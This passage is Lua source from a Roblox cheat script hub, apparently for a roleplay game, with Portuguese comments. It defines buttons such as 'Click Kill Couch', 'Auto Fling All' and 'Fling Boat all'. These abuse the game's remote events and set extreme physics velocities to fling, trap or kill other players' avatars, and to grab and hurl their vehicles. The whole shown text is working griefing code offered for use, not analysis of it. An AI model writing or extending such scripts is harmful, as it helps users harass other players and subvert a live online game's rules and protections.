					if child:IsA("AlignPosition") or child:IsA("Torque") or child:IsA("Attachment") then
						child:Destroy()
					end
				end

				Instance.new("BoolValue", p78).Name = "Luscaa_Attached"

				local Attachment2 = Instance.new("Attachment", p78)
				local AlignPosition = Instance.new("AlignPosition", p78)

				AlignPosition.Attachment0 = Attachment2
				AlignPosition.Attachment1 = Attachment
				AlignPosition.MaxForce = 1e20
				AlignPosition.MaxVelocity = math.huge
				AlignPosition.Responsiveness = 99999

				local Torque = Instance.new("Torque", p78)

				Torque.Attachment0 = Attachment2
				Torque.RelativeTo = Enum.ActuatorRelativeTo.World
				Torque.Torque = Vector3.new(math.random(-1000000, 1000000) * 10000, math.random(-1000000, 1000000) * 10000, math.random(-1000000, 1000000) * 10000)
				table.insert(t33, {
					Part = p78,
					Align = AlignPosition
				})
			end

			for _, descendant in ipairs(Workspace2:GetDescendants()) do
				if descendant:IsA("BasePart") and string.find(descendant.Name, "Door") then
					v787(descendant)
				end
			end

			Workspace2.DescendantAdded:Connect(function(descendant)
				if descendant:IsA("BasePart") and string.find(descendant.Name, "Door") then
					v787(descendant)
				end
			end)

			local function v795(p79)
				local Character2 = p79.Character

				if not Character2 then
					return
				end

				local HumanoidRootPart3 = Character2:FindFirstChild("HumanoidRootPart")

				if not HumanoidRootPart3 then
					return
				end

				local ChaosHub_TargetAttachment = HumanoidRootPart3:FindFirstChild("ChaosHub_TargetAttachment")

				if not ChaosHub_TargetAttachment then
					ChaosHub_TargetAttachment = Instance.new("Attachment", HumanoidRootPart3)
					ChaosHub_TargetAttachment.Name = "ChaosHub_TargetAttachment"
				end

				for _, v1 in ipairs(t33) do
					if v1.Align then
						v1.Align.Attachment1 = ChaosHub_TargetAttachment
					end
				end

				local now = tick()

				while tick() - now < 5 do
					if HumanoidRootPart3.Velocity.Magnitude >= 20 then
						break
					else
						RunService3.Heartbeat:Wait()
					end
				end

				for _, v1 in ipairs(t33) do
					if v1.Align then
						v1.Align.Attachment1 = Attachment
					end
				end
			end

			UserInputService.TouchTap:Connect(function(p80, p81)
				if p81 then
					return
				end

				local v804 = p80[1]
				local v805 = Workspace2.CurrentCamera:ScreenPointToRay(v804.X, v804.Y)
				local hit = Workspace2:Raycast(v805.Origin, v805.Direction * 1000)

				if hit and hit.Instance then
					local playerFromCharacter = Players5:GetPlayerFromCharacter(hit.Instance:FindFirstAncestorOfClass("Model"))

					if playerFromCharacter and playerFromCharacter ~= LocalPlayer5 then
						v795(playerFromCharacter)
					end
				end
			end)
		end
	})
	v126:AddButton({
		Name = "Click Fling Couch (Tool)",
		Callback = function()
			local Players5 = game:GetService("Players")
			local ReplicatedStorage3 = game:GetService("ReplicatedStorage")
			local UserInputService = game:GetService("UserInputService")
			local LocalPlayer5 = Players5.LocalPlayer
			local u812 = true
			local u813 = false
			local Backpack = LocalPlayer5:WaitForChild("Backpack")
			local v815

			if not Backpack:FindFirstChild("Click Fling Couch") then
				local Tool

				if LocalPlayer5.Character then
					if not LocalPlayer5.Character:FindFirstChild("Click Fling Couch") then
						Tool = Instance.new("Tool")
						Tool.Name = "Click Fling Couch"
						Tool.RequiresHandle = false
						Tool.CanBeDropped = false
						Tool.Equipped:Connect(function()
							u813 = true
						end)
						Tool.Unequipped:Connect(function()
							u813 = false
						end)
						Tool.Parent = Backpack
					end
				else
					Tool = Instance.new("Tool")
					Tool.Name = "Click Fling Couch"
					Tool.RequiresHandle = false
					Tool.CanBeDropped = false
					Tool.Equipped:Connect(function()
						u813 = true
					end)
					Tool.Unequipped:Connect(function()
						u813 = false
					end)
					Tool.Parent = Backpack
					v815 = function(p82)
						if not u813 then
							return
						end

						if p82 and p82.Character then
							if p82 ~= LocalPlayer5 then
								local u817 = true
								local HumanoidRootPart2 = LocalPlayer5.Character and LocalPlayer5.Character:FindFirstChild("HumanoidRootPart")
								local HumanoidRootPart3 = p82.Character and p82.Character:FindFirstChild("HumanoidRootPart")

								if not HumanoidRootPart2 or not HumanoidRootPart3 then
									return
								end

								local Character2 = LocalPlayer5.Character
								local Humanoid2 = Character2:FindFirstChildOfClass("Humanoid")
								local CFrame_ = HumanoidRootPart2.CFrame

								ReplicatedStorage3:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer("ClearAllTools")
								task.wait(0.2)
								ReplicatedStorage3.RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "Couch")
								task.wait(0.3)

								local Couch = LocalPlayer5.Backpack:FindFirstChild("Couch")

								if Couch then
									Couch.Parent = Character2
								end

								task.wait(0.1)
								game:GetService("VirtualInputManager"):SendKeyEvent(true, Enum.KeyCode.F, false, game)
								task.wait(0.25)
								workspace.FallenPartsDestroyHeight = (0/0)

								local BodyVelocity = Instance.new("BodyVelocity")

								BodyVelocity.Name = "ForcaJogada"
								BodyVelocity.Velocity = Vector3.new(900000000, 900000000, 900000000)
								BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
								BodyVelocity.Parent = HumanoidRootPart2
								Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
								Humanoid2.PlatformStand = false
								workspace.CurrentCamera.CameraSubject = p82.Character:FindFirstChild("Head") or HumanoidRootPart3
								task.spawn(function()
									local n19 = 0
									local t34 = { HumanoidRootPart2 }

									while u817 and p82 and p82.Character do
										if p82.Character:FindFirstChildOfClass("Humanoid") then
											if not p82.Character:FindFirstChildOfClass("Humanoid").Sit then
												n19 += 50

												for _ in ipairs(t34) do
													local HumanoidRootPart4 = p82.Character.HumanoidRootPart

													HumanoidRootPart2.CFrame = CFrame.new(HumanoidRootPart4.Position + HumanoidRootPart4.Velocity / 1.5) * CFrame.Angles(math.rad(n19), 0, 0)
												end

												HumanoidRootPart2.Velocity = Vector3.new(900000000, 900000000, 900000000)
												HumanoidRootPart2.RotVelocity = Vector3.new(900000000, 900000000, 900000000)
												task.wait()

												continue
											end
										end

										break
									end

									u817 = false
									BodyVelocity:Destroy()
									Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
									Humanoid2.PlatformStand = false
									HumanoidRootPart2.CFrame = CFrame_
									workspace.CurrentCamera.CameraSubject = Humanoid2

									for _, descendant in pairs(Character2:GetDescendants()) do
										if descendant:IsA("BasePart") then
											descendant.Velocity = Vector3.zero
											descendant.RotVelocity = Vector3.zero
										end
									end

									Humanoid2:UnequipTools()
									ReplicatedStorage3.RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "Couch")
								end)

								while u817 do
									task.wait()
								end

								return
							end
						end
					end
					UserInputService.TouchTap:Connect(function(p83, p84)
						if p84 or not u812 or not u813 then
							return
						end

						local v831 = p83[1]
						local v832 = workspace.CurrentCamera:ScreenPointToRay(v831.X, v831.Y)
						local hit = workspace:Raycast(v832.Origin, v832.Direction * 1000)

						if hit and hit.Instance then
							local playerFromCharacter = Players5:GetPlayerFromCharacter(hit.Instance:FindFirstAncestorOfClass("Model"))

							if playerFromCharacter and playerFromCharacter ~= LocalPlayer5 then
								u812 = false
								v815(playerFromCharacter)
								task.delay(2, function()
									u812 = true
								end)
							end
						end
					end)

					return
				end
			end

			v815 = function(p85)
				if not u813 then
					return
				end

				if p85 and p85.Character then
					if p85 ~= LocalPlayer5 then
						local u835 = true
						local HumanoidRootPart2 = LocalPlayer5.Character and LocalPlayer5.Character:FindFirstChild("HumanoidRootPart")
						local HumanoidRootPart3 = p85.Character and p85.Character:FindFirstChild("HumanoidRootPart")

						if not HumanoidRootPart2 or not HumanoidRootPart3 then
							return
						end

						local Character2 = LocalPlayer5.Character
						local Humanoid2 = Character2:FindFirstChildOfClass("Humanoid")
						local CFrame_ = HumanoidRootPart2.CFrame

						ReplicatedStorage3:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer("ClearAllTools")
						task.wait(0.2)
						ReplicatedStorage3.RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "Couch")
						task.wait(0.3)

						local Couch = LocalPlayer5.Backpack:FindFirstChild("Couch")

						if Couch then
							Couch.Parent = Character2
						end

						task.wait(0.1)
						game:GetService("VirtualInputManager"):SendKeyEvent(true, Enum.KeyCode.F, false, game)
						task.wait(0.25)
						workspace.FallenPartsDestroyHeight = (0/0)

						local BodyVelocity = Instance.new("BodyVelocity")

						BodyVelocity.Name = "ForcaJogada"
						BodyVelocity.Velocity = Vector3.new(900000000, 900000000, 900000000)
						BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
						BodyVelocity.Parent = HumanoidRootPart2
						Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
						Humanoid2.PlatformStand = false
						workspace.CurrentCamera.CameraSubject = p85.Character:FindFirstChild("Head") or HumanoidRootPart3
						task.spawn(function()
							local n20 = 0
							local t35 = { HumanoidRootPart2 }

							while u835 and p85 and p85.Character do
								if p85.Character:FindFirstChildOfClass("Humanoid") then
									if not p85.Character:FindFirstChildOfClass("Humanoid").Sit then
										n20 += 50

										for _ in ipairs(t35) do
											local HumanoidRootPart4 = p85.Character.HumanoidRootPart

											HumanoidRootPart2.CFrame = CFrame.new(HumanoidRootPart4.Position + HumanoidRootPart4.Velocity / 1.5) * CFrame.Angles(math.rad(n20), 0, 0)
										end

										HumanoidRootPart2.Velocity = Vector3.new(900000000, 900000000, 900000000)
										HumanoidRootPart2.RotVelocity = Vector3.new(900000000, 900000000, 900000000)
										task.wait()

										continue
									end
								end

								break
							end

							u835 = false
							BodyVelocity:Destroy()
							Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
							Humanoid2.PlatformStand = false
							HumanoidRootPart2.CFrame = CFrame_
							workspace.CurrentCamera.CameraSubject = Humanoid2

							for _, descendant in pairs(Character2:GetDescendants()) do
								if descendant:IsA("BasePart") then
									descendant.Velocity = Vector3.zero
									descendant.RotVelocity = Vector3.zero
								end
							end

							Humanoid2:UnequipTools()
							ReplicatedStorage3.RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "Couch")
						end)

						while u835 do
							task.wait()
						end

						return
					end
				end
			end
			UserInputService.TouchTap:Connect(function(p86, p87)
				if p87 or not u812 or not u813 then
					return
				end

				local v849 = p86[1]
				local v850 = workspace.CurrentCamera:ScreenPointToRay(v849.X, v849.Y)
				local hit = workspace:Raycast(v850.Origin, v850.Direction * 1000)

				if hit and hit.Instance then
					local playerFromCharacter = Players5:GetPlayerFromCharacter(hit.Instance:FindFirstAncestorOfClass("Model"))

					if playerFromCharacter and playerFromCharacter ~= LocalPlayer5 then
						u812 = false
						v815(playerFromCharacter)
						task.delay(2, function()
							u812 = true
						end)
					end
				end
			end)
		end
	})
	v126:AddButton({
		Name = "Click Fling Ball (Tool)",
		Callback = function()
			local Players5 = game:GetService("Players")

			game:GetService("ReplicatedStorage")

			local Workspace2 = game:GetService("Workspace")
			local UserInputService = game:GetService("UserInputService")
			local CurrentCamera = Workspace2.CurrentCamera
			local LocalPlayer5 = Players5.LocalPlayer
			local u858 = false
			local Backpack = LocalPlayer5:WaitForChild("Backpack")

			if not Backpack:FindFirstChild("Click Fling Ball") then
				local Tool = Instance.new("Tool")

				Tool.Name = "Click Fling Ball"
				Tool.RequiresHandle = false
				Tool.CanBeDropped = false
				Tool.Equipped:Connect(function()
					u858 = true
				end)
				Tool.Unequipped:Connect(function()
					u858 = false
				end)
				Tool.Parent = Backpack
			end

			UserInputService.TouchTap:Connect(function(p88, p89)
				if not u858 or p89 then
					return
				end

				local v861 = p88[1]
				local v862 = CurrentCamera:ScreenPointToRay(v861.X, v861.Y)
				local hit = Workspace2:Raycast(v862.Origin, v862.Direction * 1000)

				if hit and hit.Instance then
					local Model = hit.Instance:FindFirstAncestorOfClass("Model")
					local playerFromCharacter = Players5:GetPlayerFromCharacter(Model)

					if playerFromCharacter and playerFromCharacter ~= LocalPlayer5 then
						v615(playerFromCharacter)
					end
				end
			end)
		end
	})
	v126:AddButton({
		Name = "Click Kill Couch (Tool)",
		Callback = function()
			local Players5 = game:GetService("Players")
			local ReplicatedStorage3 = game:GetService("ReplicatedStorage")
			local RunService3 = game:GetService("RunService")
			local Workspace2 = game:GetService("Workspace")
			local UserInputService = game:GetService("UserInputService")
			local LocalPlayer5 = Players5.LocalPlayer
			local CurrentCamera = Workspace2.CurrentCamera
			local u873 = false
			local Name
			local connection
			local u876 = false
			local Part
			local CFrame_
			local HumanoidRootPart2
			local Backpack = LocalPlayer5:WaitForChild("Backpack")

			if not Backpack:FindFirstChild("Click Kill Couch") then
				local Tool = Instance.new("Tool")

				Tool.Name = "Click Kill Couch"
				Tool.RequiresHandle = false
				Tool.CanBeDropped = false
				Tool.Equipped:Connect(function()
					u873 = true
				end)
				Tool.Unequipped:Connect(function()
					u873 = false
					Name = nil
					limparSofa()
				end)
				Tool.Parent = Backpack
			end

			limparSofa = function()
				if connection then
					connection:Disconnect()
					connection = nil
				end

				if u876 then
					local Character2 = LocalPlayer5.Character

					if Character2 then
						local Couch = Character2:FindFirstChild("Couch")

						if Couch then
							Couch.Parent = LocalPlayer5.Backpack
							u876 = false
						end
					end
				end

				if Part then
					Part:Destroy()
					Part = nil
				end

				if getgenv().AntiSit then
					getgenv().AntiSit:Set(false)
				end

				local Humanoid2 = LocalPlayer5.Character and LocalPlayer5.Character:FindFirstChildOfClass("Humanoid")

				if Humanoid2 then
					Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Physics, true)
					Humanoid2:ChangeState(Enum.HumanoidStateType.GettingUp)
				end

				if CFrame_ and HumanoidRootPart2 then
					HumanoidRootPart2.CFrame = CFrame_
					CFrame_ = nil
				end
			end
			pegarSofa = function()
				local Character2 = LocalPlayer5.Character

				if not Character2 then
					return
				end

				local Backpack2 = LocalPlayer5.Backpack

				if not Backpack2:FindFirstChild("Couch") then
					if not Character2:FindFirstChild("Couch") then
						ReplicatedStorage3.RE["1Too1l"]:InvokeServer(unpack({
							"PickingTools",
							"Couch"
						}))
						task.wait(0.1)
					end
				end

				local Couch = Backpack2:FindFirstChild("Couch") or Character2:FindFirstChild("Couch")

				if Couch then
					Couch.Parent = Character2
					u876 = true
				end
			end
			posAleatoriaAbaixo = function(p90)
				local HumanoidRootPart3 = p90:FindFirstChild("HumanoidRootPart")

				if HumanoidRootPart3 then
					return HumanoidRootPart3.Position + Vector3.new(math.random(-2, 2), -5.1, math.random(-2, 2))
				end

				return Vector3.new()
			end
			tpAbaixo = function(p91)
				if p91 then
					if p91.Character then
						if p91.Character:FindFirstChild("HumanoidRootPart") then
							local Character2 = LocalPlayer5.Character
							local HumanoidRootPart3 = Character2 and Character2:FindFirstChild("HumanoidRootPart")
							local Humanoid2 = Character2 and Character2:FindFirstChildOfClass("Humanoid")

							if not HumanoidRootPart3 or not Humanoid2 then
								return
							end

							Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Physics, false)

							if not Part then
								Part = Instance.new("Part")
								Part.Size = Vector3.new(10, 1, 10)
								Part.Anchored = true
								Part.CanCollide = true
								Part.Transparency = 0.5
								Part.Parent = Workspace2
							end

							local v892 = posAleatoriaAbaixo(p91.Character)

							Part.Position = v892
							HumanoidRootPart3.CFrame = CFrame.new(v892)
							Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Physics, true)

							return
						end
					end
				end
			end
			arremessarComSofa = function(p92)
				if not p92 then
					return
				end

				Name = p92.Name

				local Character2 = LocalPlayer5.Character

				if not Character2 then
					return
				end

				CFrame_ = Character2:FindFirstChild("HumanoidRootPart") and Character2.HumanoidRootPart.CFrame
				HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")
				pegarSofa()
				connection = RunService3.Heartbeat:Connect(function()
					local v894 = Players5:FindFirstChild(Name)

					if v894 and v894.Character then
						if v894.Character:FindFirstChild("Humanoid") then
							if getgenv().AntiSit then
								getgenv().AntiSit:Set(true)
							end

							tpAbaixo(v894)

							return
						end
					end

					limparSofa()
				end)
				task.spawn(function()
					local v895 = Players5:FindFirstChild(Name)

					while v895 and v895.Character do
						if not v895.Character:FindFirstChild("Humanoid") then
							break
						end

						task.wait(0.05)

						if v895.Character.Humanoid.SeatPart then
							local cFrame = CFrame.new(265.46, -450.83, -59.93)

							v895.Character.HumanoidRootPart.CFrame = cFrame
							LocalPlayer5.Character.HumanoidRootPart.CFrame = cFrame
							task.wait(0.4)
							limparSofa()
							task.wait(0.2)

							if CFrame_ then
								LocalPlayer5.Character.HumanoidRootPart.CFrame = CFrame_
							end

							break
						end
					end
				end)
			end
			UserInputService.TouchTap:Connect(function(p93, p94)
				if u873 then
					if not p94 then
						local v897 = p93[1]
						local v898 = CurrentCamera:ScreenPointToRay(v897.X, v897.Y)
						local hit = Workspace2:Raycast(v898.Origin, v898.Direction * 1000)

						if hit and hit.Instance then
							local Model = hit.Instance:FindFirstAncestorOfClass("Model")
							local playerFromCharacter = Players5:GetPlayerFromCharacter(Model)

							if playerFromCharacter and playerFromCharacter ~= LocalPlayer5 then
								arremessarComSofa(playerFromCharacter)
							end
						end

						return
					end
				end
			end)
		end
	})
	v126:AddSection({
		Name = "All methods"
	})
	print("Kill All Bus button created")
	print("House Ban kill All button created")
	v126:AddButton({
		Name = "Fling Boat all",
		Callback = function()
			local LocalPlayer5 = game.Players.LocalPlayer
			local Character2 = LocalPlayer5.Character
			local Humanoid2 = Character2:FindFirstChildOfClass("Humanoid")
			local HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")
			local Vehicles = game.Workspace:FindFirstChild("Vehicles")
			local CFrame_ = HumanoidRootPart2.CFrame
			local n21 = 0

			if not Vehicles:FindFirstChild(LocalPlayer5.Name .. "Car") and HumanoidRootPart2 then
				HumanoidRootPart2.CFrame = CFrame.new(1754, -2, 58)
				task.wait(0.5)
				game:GetService("ReplicatedStorage").RE:FindFirstChild("1Ca1r"):FireServer("PickingBoat", "MilitaryBoatFree")
				task.wait(0.5)

				local v909 = Vehicles:FindFirstChild(LocalPlayer5.Name .. "Car")

				task.wait(0.5)

				local VehicleSeat = v909:FindFirstChild("Body") and v909.Body:FindFirstChild("VehicleSeat")

				if VehicleSeat then
					repeat
						task.wait()
						HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, math.random(-1, 1), 0)
					until Humanoid2.Sit
				end
			end

			task.wait(0.5)

			local v911 = Vehicles:FindFirstChild(LocalPlayer5.Name .. "Car")

			if v911 and not Humanoid2.Sit then
				local VehicleSeat = v911:FindFirstChild("Body") and v911.Body:FindFirstChild("VehicleSeat")

				if VehicleSeat then
					repeat
						task.wait()
						HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, math.random(-1, 1), 0)
					until Humanoid2.Sit
				end
			end

			local BodyGyro = Instance.new("BodyGyro")

			BodyGyro.Parent = v911.PrimaryPart
			BodyGyro.MaxTorque = Vector3.new(10000000, 10000000, 10000000)
			BodyGyro.P = 10000000
			BodyGyro.CFrame = v911.PrimaryPart.CFrame * CFrame.Angles(0, math.rad(90), 0)

			local function v914(p95, p96)
				n21 = 0

				local v915 = tick() + 1

				while tick() < v915 do
					n21 += 100
					task.wait()

					local function v916(p97, p98, p99)
						v911:SetPrimaryPartCFrame(CFrame.new(p97.Position) * p98 * p99)
					end

					v916(p96, CFrame.new(0, 3, 0), CFrame.Angles(math.rad(n21), 0, 0))
					v916(p96, CFrame.new(0, -1.5, 2), CFrame.Angles(math.rad(n21), 0, 0))
					v916(p96, CFrame.new(2, 1.5, 2.25), CFrame.Angles(math.rad(50), 0, 0))
					v916(p96, CFrame.new(-2.25, -1.5, 2.25), CFrame.Angles(math.rad(30), 0, 0))
					v916(p96, CFrame.new(0, 1.5, 0), CFrame.Angles(math.rad(n21), 0, 0))
					v916(p96, CFrame.new(0, -1.5, 0), CFrame.Angles(math.rad(n21), 0, 0))
				end
			end

			for _, player in pairs(game.Players:GetPlayers()) do
				if player ~= LocalPlayer5 or table.find(Whitelist, target.Name) == nil then
					local Character3 = player.Character
					local Humanoid3 = Character3 and Character3:FindFirstChildOfClass("Humanoid")
					local HumanoidRootPart3 = Character3 and Character3:FindFirstChild("HumanoidRootPart")

					if Character3 and Humanoid3 and HumanoidRootPart3 then
						v914(Character3, HumanoidRootPart3, Humanoid3)
					end
				end
			end

			task.wait(0.5)
			v911:SetPrimaryPartCFrame(CFrame.new(0, 0, 0))
			task.wait(0.5)
			Humanoid2.Sit = false
			task.wait(0.5)
			HumanoidRootPart2.CFrame = CFrame_
			BodyGyro:Destroy()
		end
	})
	print("Fling Boat All button created")
	v126:AddButton({
		Name = "Auto Fling All",
		Callback = function()
			local Players5 = game:GetService("Players")
			local ReplicatedStorage3 = game:GetService("ReplicatedStorage")
			local LocalPlayer5 = Players5.LocalPlayer

			local function v925(p100)
				if not p100 or not p100.Character or p100 == LocalPlayer5 or table.find(Whitelist, p100.Name) ~= nil then
					return
				end

				local u926 = true
				local HumanoidRootPart2 = LocalPlayer5.Character and LocalPlayer5.Character:FindFirstChild("HumanoidRootPart")
				local HumanoidRootPart3 = p100.Character and p100.Character:FindFirstChild("HumanoidRootPart")

				if not HumanoidRootPart2 or not HumanoidRootPart3 then
					return
				end

				local Character2 = LocalPlayer5.Character
				local Humanoid2 = Character2:FindFirstChildOfClass("Humanoid")
				local CFrame_ = HumanoidRootPart2.CFrame

				ReplicatedStorage3:WaitForChild("RE"):WaitForChild("1Clea1rTool1s"):FireServer("ClearAllTools")
				task.wait(0.2)
				ReplicatedStorage3.RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "Couch")
				task.wait(0.3)

				local Couch = LocalPlayer5.Backpack:FindFirstChild("Couch")

				if Couch then
					Couch.Parent = Character2
				end

				task.wait(0.1)
				game:GetService("VirtualInputManager"):SendKeyEvent(true, Enum.KeyCode.F, false, game)
				task.wait(0.25)
				workspace.FallenPartsDestroyHeight = (0/0)

				local BodyVelocity = Instance.new("BodyVelocity")

				BodyVelocity.Name = "FlingForce"
				BodyVelocity.Velocity = Vector3.new(900000000, 900000000, 900000000)
				BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
				BodyVelocity.Parent = HumanoidRootPart2
				Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
				Humanoid2.PlatformStand = false
				workspace.CurrentCamera.CameraSubject = p100.Character:FindFirstChild("Head") or HumanoidRootPart3
				task.spawn(function()
					local n22 = 0
					local t36 = { HumanoidRootPart2 }

					while u926 and p100 and p100.Character do
						if p100.Character:FindFirstChildOfClass("Humanoid") then
							if not p100.Character:FindFirstChildOfClass("Humanoid").Sit then
								n22 += 50

								for _ in ipairs(t36) do
									local HumanoidRootPart4 = p100.Character.HumanoidRootPart

									HumanoidRootPart2.CFrame = CFrame.new(HumanoidRootPart4.Position + HumanoidRootPart4.Velocity / 1.5) * CFrame.Angles(math.rad(n22), 0, 0)
								end

								HumanoidRootPart2.Velocity = Vector3.new(900000000, 900000000, 900000000)
								HumanoidRootPart2.RotVelocity = Vector3.new(900000000, 900000000, 900000000)
								task.wait()

								continue
							end
						end

						break
					end

					u926 = false
					BodyVelocity:Destroy()
					Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
					Humanoid2.PlatformStand = false
					HumanoidRootPart2.CFrame = CFrame_
					workspace.CurrentCamera.CameraSubject = Humanoid2

					for _, descendant in pairs(Character2:GetDescendants()) do
						if descendant:IsA("BasePart") then
							descendant.Velocity = Vector3.zero
							descendant.RotVelocity = Vector3.zero
						end
					end

					Humanoid2:UnequipTools()
					ReplicatedStorage3.RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "Couch")
				end)

				while u926 do
					task.wait()
				end
			end

			for _, player in ipairs(Players5:GetPlayers()) do
				v925(player)
			end
		end
	})
	print("Kill All Couch button created")
	v126:AddButton({
		Name = "Fling Ball all",
		Callback = function()
			for _, player in pairs(Players4:GetPlayers()) do
				if player ~= game.Players.LocalPlayer and player.Character then
					v615(player)
					pcall(function()
						if player.Character.HumanoidRootPart.Velocity.Magnitude < 1000 then
							return v615(player)
						end
					end)
				end
			end
		end
	})
end)
if not ok then warn('[Troll Players] erro: ' .. tostring(err)) end
end

local CarTab = Window:MakeTab({"Vehicles", "car"})

-- ============================================
-- ============================================
-- GRAB & THROW CLOSEST CAR (2 cliques, alinhado)
-- ============================================
CarTab:AddSection({"Grab & Throw"})

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local Workspace = game:GetService("Workspace")
local LocalPlayer = Players.LocalPlayer

local grabActive = false
local grabConn = nil
local currentCar = nil
local currentMainPart = nil
local targetPart = nil

local function getClosestCar()
    local character = LocalPlayer.Character
    local hrp = character and character:FindFirstChild("HumanoidRootPart")
    if not hrp then return nil end

    local vehiclesFolder = Workspace:FindFirstChild("Vehicles")
    if not vehiclesFolder then return nil end

    local closest, shortestDistance = nil, 120
    for _, vehicle in ipairs(vehiclesFolder:GetChildren()) do
        local primary = vehicle.PrimaryPart
            or vehicle:FindFirstChild("Body", true)
            or vehicle:FindFirstChild("Chassis", true)
            or vehicle:FindFirstChildWhichIsA("BasePart")

        if primary and primary:IsA("BasePart") and not primary.Anchored then
            local distance = (hrp.Position - primary.Position).Magnitude
            if distance < shortestDistance then
                shortestDistance = distance
                closest = vehicle
            end
        end
    end
    return closest
end

local function clearGrab()
    if grabConn then
        grabConn:Disconnect()
        grabConn = nil
    end

    if currentCar then
        for _, obj in ipairs(currentCar:GetDescendants()) do
            if obj.Name == "SolyxGrabAttach"
                or obj.Name == "SolyxGrabAlign"
                or obj.Name == "SolyxGrabOrientation" then
                obj:Destroy()
            end
        end
    end

    if targetPart then
        targetPart:Destroy()
        targetPart = nil
    end

    currentCar = nil
    currentMainPart = nil
    grabActive = false
end

CarTab:AddButton({
    Name = "Grab & Throw Closest Car",
    Description = "1º clique: segura o carro. 2º clique: lança forte na direção da mira.",
    Callback = function()
        -- Segundo clique: lança o mesmo carro que já está preso.
        if grabActive then
            local launchPart = currentMainPart
            local camera = Workspace.CurrentCamera
            local direction = camera and camera.CFrame.LookVector or Vector3.new(0, 0, -1)
            if direction.Magnitude < 0.001 then
                direction = Vector3.new(0, 0, -1)
            end
            direction = direction.Unit

            clearGrab()
            -- Espera a remoção dos alinhadores antes de aplicar o impulso.
            task.wait()
            if launchPart and launchPart.Parent then
                launchPart.AssemblyAngularVelocity = Vector3.zero
                launchPart.AssemblyLinearVelocity = direction * 450
            end
            return
        end

        -- Primeiro clique: apenas pega e mantém o carro; não lança automaticamente.
        local car = getClosestCar()
        if not car then
            warn("[Solyx Hub] Nenhum carro próximo encontrado!")
            return
        end

        local character = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
        local hrp = character:WaitForChild("HumanoidRootPart")
        local mainPart = car.PrimaryPart
            or car:FindFirstChild("Body", true)
            or car:FindFirstChild("Chassis", true)
            or car:FindFirstChildWhichIsA("BasePart")

        if not mainPart or not mainPart:IsA("BasePart") or mainPart.Anchored then
            warn("[Solyx Hub] Não foi possível pegar a parte principal do carro.")
            return
        end

        currentCar = car
        currentMainPart = mainPart
        grabActive = true

        targetPart = Instance.new("Part")
        targetPart.Name = "SolyxGrabTarget"
        targetPart.Size = Vector3.new(1, 1, 1)
        targetPart.Transparency = 1
        targetPart.Anchored = true
        targetPart.CanCollide = false
        targetPart.CanTouch = false
        targetPart.CanQuery = false
        targetPart.Parent = Workspace

        local targetAttachment = Instance.new("Attachment")
        targetAttachment.Name = "SolyxGrabTargetAttach"
        targetAttachment.Parent = targetPart

        for _, child in ipairs(mainPart:GetChildren()) do
            if child.Name == "SolyxGrabAttach"
                or child.Name == "SolyxGrabAlign"
                or child.Name == "SolyxGrabOrientation" then
                child:Destroy()
            end
        end

        local carAttachment = Instance.new("Attachment")
        carAttachment.Name = "SolyxGrabAttach"
        carAttachment.Parent = mainPart

        local align = Instance.new("AlignPosition")
        align.Name = "SolyxGrabAlign"
        align.Mode = Enum.PositionAlignmentMode.TwoAttachment
        align.Attachment0 = carAttachment
        align.Attachment1 = targetAttachment
        align.ApplyAtCenterOfMass = true
        align.RigidityEnabled = false
        align.MaxForce = 1e9
        align.MaxVelocity = 220
        align.Responsiveness = 45
        align.Parent = mainPart

        local orientation = Instance.new("AlignOrientation")
        orientation.Name = "SolyxGrabOrientation"
        orientation.Mode = Enum.OrientationAlignmentMode.OneAttachment
        orientation.Attachment0 = carAttachment
        orientation.RigidityEnabled = false
        orientation.MaxTorque = 1e9
        orientation.Responsiveness = 50
        orientation.Parent = mainPart

        grabConn = RunService.Heartbeat:Connect(function()
            if not grabActive or not hrp.Parent or not currentCar or not currentCar.Parent
                or not mainPart.Parent or not targetPart or not targetPart.Parent then
                clearGrab()
                return
            end

            local camera = Workspace.CurrentCamera
            local aim = camera and camera.CFrame.LookVector or hrp.CFrame.LookVector
            local flatAim = Vector3.new(aim.X, 0, aim.Z)
            if flatAim.Magnitude < 0.01 then
                flatAim = Vector3.new(hrp.CFrame.LookVector.X, 0, hrp.CFrame.LookVector.Z)
            end
            flatAim = flatAim.Unit

            local targetPosition = hrp.Position + flatAim * 14 + Vector3.new(0, 3, 0)
            targetPart.CFrame = CFrame.lookAt(targetPosition, targetPosition + flatAim)
            mainPart.AssemblyAngularVelocity = Vector3.zero
            orientation.CFrame = CFrame.lookAt(Vector3.zero, flatAim)
        end)
    end
})

CarTab:AddParagraph({
    Title = "Como usar",
    Content = "Clique uma vez para segurar o carro mais próximo (até 120 studs). Mire com a câmera e clique novamente para lançá-lo forte, reto na direção da mira. O primeiro clique não lança automaticamente."
})

local Section = CarTab:AddSection({"Speed Functions"})

local speedValue = 200
local turboValue = 11.3

local function getAllCars()
    local cars = {}
    if workspace:FindFirstChild("Vehicles") then
        for _, vehicle in pairs(workspace.Vehicles:GetChildren()) do
